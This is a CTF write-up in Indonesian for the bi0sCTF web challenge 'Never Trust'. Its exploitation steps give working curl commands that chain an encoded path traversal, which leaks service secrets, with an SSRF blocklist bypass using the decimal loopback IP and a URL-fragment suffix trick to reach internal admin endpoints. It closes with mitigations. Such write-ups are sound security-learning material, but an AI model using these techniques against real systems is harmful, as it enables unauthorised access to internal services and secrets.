# Never Trust (bi0sCTF) - Writeup

## Pendauluan
Soal ini adalah soal kategori Web pada kompetisi CTF bi0sCTF 2026 yang diselenggarakan pada 5 Desember 2026 hingga 7 Desember 2026

## Ringkasan
- **Kategori:** Web / SSRF
- **Flag:** `bi0sCTF{5la+cI4lcjN1AIIiImVOfg==}`
- **Instance:** `http://3.111.13.29:34635`
- **Deskripsi:** "I trusted, will you ??" (Author: Zen5kee1)

## Struktur service
Source (`never_trust.zip`):
- `challenge/app.py` - gateway publik (port 8000). UI "Amazhip Ticket Lookup".
- `challenge/internal.py` - service internal di `127.0.0.1` pada port acak `9000-9999`.
- `challenge/start.sh` - generate secret runtime lalu menjalankan kedua service.
- `challenge/themes/amazhip.json` - konfigurasi header.

`start.sh` membuat secret acak saat start:
- `SERVICE_KEY = ops-<3 byte hex>`
- `ADMIN_PREFIX = /ops/v2/<4 byte hex>`
- disimpan ke `runtime/ops.json` (`{"service_key": ..., "admin_prefix": ...}`)
- `internal.py` membaca `SERVICE_KEY`, `ADMIN_PREFIX`, `FLAG` dari env/stdin.

## Analisis vuln

### 1) Path traversal di `/assets`
`app.py`:
```py
raw_query = urlparse(self.path).query
if ".." in raw_query:
    return self.send_json(400, {"error": "bad asset name"})
name = parse_qs(raw_query).get("name", [""])[0]
full = os.path.normpath(os.path.join(ASSETS_DIR, name))
```
- Filter `..` hanya mengecek **raw query literal**.
- `parse_qs()` melakukan URL-decode, sehingga `%2e%2e` lolos filter lalu menjadi `..`.
- Hasil `normpath(join(...))` tidak divalidasi harus tetap di dalam `ASSETS_DIR`.

Akibatnya bisa baca file di luar `web/assets`, termasuk `runtime/ops.json`.

### 2) SSRF via gateway `/api/query`
Gateway menerima:
- URL dari header `X-Amazhip-Url`
- Token dari header `X-Amazhip-Token`

Lalu memvalidasi:
- scheme harus `http/https`
- hostname tidak boleh mengandung: `localhost`, `127`, `0.0.0.0`, `::1`, `169.254`, `10.`, `192.168.`, `172.16.`

Kemudian gateway melakukan request server-side:
```py
target = url.rstrip("/") + "/rest/api/2/myself"
req = urllib.request.Request(target, headers={"Authorization": f"Bearer {token}"})
```
dan mengembalikan status/body upstream.

Bypass blocklist: gunakan IP loopback desimal `2130706433` (setara `127.0.0.1`) karena string `2130706433` tidak mengandung substring yang diblokir.

### 3) Endpoint internal sensitif
`internal.py`:
- `GET /rest/api/2/myself` -> info service.
- `GET {ADMIN_PREFIX}/audit/export` (butuh `Authorization: Bearer {SERVICE_KEY}`) -> menghasilkan ticket one-time + path download.
- `GET {ADMIN_PREFIX}/audit/download?ticket=...` -> mengembalikan flag (ticket sekali pakai).

## Eksploitasi

### Step 1 - Leak secret runtime
Traversal dengan URL-encoding (`%2e%2e`):

```bash
curl "http://3.111.13.29:34635/assets?name=%2e%2e/%2e%2e/runtime/ops.json"
```

Hasil:
```json
{"service_key": "ops-4e34e2", "admin_prefix": "/ops/v2/63463068"}
```

### Step 2 - Temukan port internal via SSRF
Internal service listen di `127.0.0.1:9000-9999`. Scan lewat gateway (bypass blocklist pakai `2130706433`):

```python
# ide: loop port 9000-9999, panggil /api/query dengan X-Amazhip-Url http://2130706433:<port>
# port yang upstream_status != 502/conn-refused dan mengembalikan JSON service adalah target
```

Hasil: port internal ditemukan pada **9221** (`/rest/api/2/myself` mengembalikan `{"accountId":"svc-internal","role":"service"}`).

### Step 3 - Netralisasi suffix `/rest/api/2/myself`
Gateway selalu menempelkan `/rest/api/2/myself` ke URL. Ini bisa dinetralisasi dengan menaruh **fragment (`#`)** di URL kita:

- URL kita: `http://2130706433:9221/ops/v2/63463068/audit/export#`
- Target yang dibentuk gateway: `.../audit/export#/rest/api/2/myself`
- Saat di-fetch, fragment di-drop sehingga request sebenarnya ke `/ops/v2/63463068/audit/export`

### Step 4 - Ambil ticket export
```bash
curl -s "http://3.111.13.29:34635/api/query" \
  -H "X-Amazhip-Url: http://2130706433:9221/ops/v2/63463068/audit/export#" \
  -H "X-Amazhip-Token: ops-4e34e2"
```

Hasil:
```json
{
  "fetched": "http://2130706433:9221/ops/v2/63463068/audit/export#/rest/api/2/myself",
  "upstream_status": 200,
  "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"download\": \"/ops/v2/63463068/audit/download?ticket=983d1b3d47a85dc4\"\n}"
}
```

### Step 5 - Download flag (ticket one-time)
```bash
curl -s "http://3.111.13.29:34635/api/query" \
  -H "X-Amazhip-Url: http://2130706433:9221/ops/v2/63463068/audit/download?ticket=983d1b3d47a85dc4#" \
  -H "X-Amazhip-Token: ops-4e34e2"
```

Hasil:
```json
{
  "fetched": "http://2130706433:9221/ops/v2/63463068/audit/download?ticket=983d1b3d47a85dc4#/rest/api/2/myself",
  "upstream_status": 200,
  "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"flag\": \"bi0sCTF{5la+cI4lcjN1AIIiImVOfg==}\"\n}"
}
```

## Flag
`bi0sCTF{5la+cI4lcjN1AIIiImVOfg==}`

## Akar masalah / mitigasi
- Jangan filter traversal hanya pada raw string; canonicalize lalu enforce path tetap di bawah base directory.
- Jangan percaya blocklist hostname string untuk SSRF; resolve DNS dan blokir IP private/loopback/link-local setelah resolve (juga handle bentuk IP desimal/oktal/IPv6-mapped).
- Jangan membangun URL target dengan konkatenasi string mentah; gunakan parser/builder URL dan allowlist path/endpoint tujuan.
- Simpan secret runtime di lokasi yang tidak bisa diakses oleh handler file statis.
